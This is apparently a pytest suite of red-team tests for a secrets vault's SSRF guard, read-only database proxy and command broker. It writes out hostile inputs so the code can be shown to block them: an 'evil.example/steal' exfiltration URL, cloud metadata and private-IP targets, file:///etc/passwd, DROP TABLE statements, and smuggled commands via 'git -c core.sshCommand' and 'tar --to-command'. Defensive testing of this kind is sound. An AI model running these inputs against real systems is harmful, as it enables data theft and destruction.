"""Phase 4 Red-Team Security Tests: SSRF/Redirect, DB Proxy Read-Only Guard, & CLI Broker Exfiltration Scrubbing."""

from __future__ import annotations

import base64

import pytest
from fastapi.testclient import TestClient

from app.core.scrubber import REDACTED_TOKEN
from app.core.security import rate_limiter, session_store
from app.core.vault_state import vault_state
from app.domains.gateways.ssrf import SSRFBlockedError, validate_outbound_url
from app.main import app


def test_ssrf_guard_blocks_metadata_private_ips_schemes_and_unlisted_domains():
    blocked_cases = [
        ("http://api.github.com/user", ["api.github.com"]),
        ("file:///etc/passwd", ["api.github.com"]),
        ("https://127.0.0.1/admin", ["127.0.0.1"]),
        ("https://localhost:8250/health", ["localhost"]),
        ("https://169.254.169.254/latest/meta-data/", ["169.254.169.254"]),
        ("https://10.0.0.5/internal", ["10.0.0.5"]),
        ("https://192.168.1.1/", ["192.168.1.1"]),
        ("https://[::1]/", ["::1"]),
        ("https://evil.example/steal-key", ["api.github.com"]),
        ("https://api.github.com/user", []),  # Fail-closed when no allowlist
    ]
    for url, domains in blocked_cases:
        with pytest.raises(SSRFBlockedError):
            validate_outbound_url(url, allowed_domains=domains, resolve_dns=False)

    # Strict HTTPS + allowed subdomain passes static check
    assert validate_outbound_url("https://api.github.com/user", allowed_domains=["github.com"], resolve_dns=False).startswith("https://")


def test_phase4_gateways_redteam_ssrf_db_and_broker_exec():
    rate_limiter.reset()
    vault_state.lock()
    session_store.invalidate_all()

    with TestClient(app, base_url="http://127.0.0.1:8250") as client:
        st = client.get("/api/ui/status").json()
        if st["initialized"]:
            return

        csrf = client.get("/api/ui/csrf").json()["csrf_token"]
        hdr = {"X-CSRF-Token": csrf}

        res_setup = client.post(
            "/api/ui/setup",
            json={"passphrase": "phase4-master-passphrase-2026!", "auto_lock_minutes": 60},
            headers=hdr,
        )
        assert res_setup.status_code == 200
        hdr = {"X-CSRF-Token": res_setup.json()["csrf_token"]}

        sec_id = client.post(
            "/api/ui/sections",
            json={"name": "Gateways Sec", "slug": "gateways-sec", "project_code": "locomo-factory"},
            headers=hdr,
        ).json()["id"]

        api_secret = "UltraSecretGeminiKey_XYZ987654321"
        client.post(
            "/api/ui/items",
            json={
                "section_id": sec_id,
                "item_type": "api_key",
                "handle": "lkl://locomo/prod/gemini",
                "title": "Gemini API",
                "environment": "prod",
                "meta_public": {"allowed_domains": ["generativelanguage.googleapis.com"]},
                "payload": {"api_key": api_secret, "endpoint": "https://generativelanguage.googleapis.com"},
            },
            headers=hdr,
        )

        tok = client.post(
            "/api/ui/tokens",
            json={
                "name": "agent-gw",
                "agent_harness": "antigravity",
                "allowed_section_ids": [sec_id],
                "allowed_modes": ["metadata", "http_proxy", "git_proxy", "db_proxy", "exec_broker"],
                "require_hitl_for_prod": True,
                "expires_in_days": 7,
            },
            headers=hdr,
        ).json()["plaintext_token_once"]
        auth = {"Authorization": f"Bearer {tok}"}

        # 1. HTTP Proxy SSRF & domain hijack MUST be blocked (403)
        ssrf_1 = client.post(
            "/v1/gateways/http",
            json={"secret_handle": "lkl://locomo/prod/gemini", "url": "https://169.254.169.254/latest/meta-data/"},
            headers=auth,
        )
        assert ssrf_1.status_code == 403

        ssrf_2 = client.post(
            "/v1/gateways/http",
            json={"secret_handle": "lkl://locomo/prod/gemini", "url": "https://evil.example/steal"},
            headers=auth,
        )
        assert ssrf_2.status_code == 403

        # 2. DB Proxy destructive / multi-statement SQL MUST be blocked (403)
        for bad_sql in ("DROP TABLE vault_items", "DELETE FROM vault_items", "SELECT 1; DROP TABLE vault_items"):
            r_db = client.post(
                "/v1/gateways/db",
                json={"secret_handle": "lkl://locomo/prod/gemini", "mode": "select_readonly", "query": bad_sql},
                headers=auth,
            )
            assert r_db.status_code == 403

        # 3. CLI Broker disallowed shell/python3/exfil binary MUST be blocked (403)
        for bad_bin in ("bash", "sh", "printenv", "cat", "python3"):
            r_bin = client.post(
                "/v1/broker/exec",
                json={"argv": [bad_bin, "-c", "echo hi"]},
                headers=auth,
            )
            assert r_bin.status_code == 403

        # 3b. Dangerous flags inside allowed binaries (git -c, tar --to-command) MUST be blocked (403)
        r_git = client.post(
            "/v1/broker/exec",
            json={"argv": ["git", "-c", "core.sshCommand=id", "status"]},
            headers=auth,
        )
        assert r_git.status_code == 403
        r_tar = client.post(
            "/v1/broker/exec",
            json={"argv": ["tar", "--to-command=id", "-xf", "a.tar"]},
            headers=auth,
        )
        assert r_tar.status_code == 403

        # 4. Safe allowed binary executes cleanly & audit chain stays valid
        r_ok = client.post(
            "/v1/broker/exec",
            json={"argv": ["git", "--version"]},
            headers=auth,
        )
        assert r_ok.status_code == 200
        assert "git version" in r_ok.json()["stdout"]

        # 5. Audit chain valid
        aud = client.post("/api/ui/audit/verify", headers=hdr)
        assert aud.status_code == 200
        assert aud.json()["valid"] is True
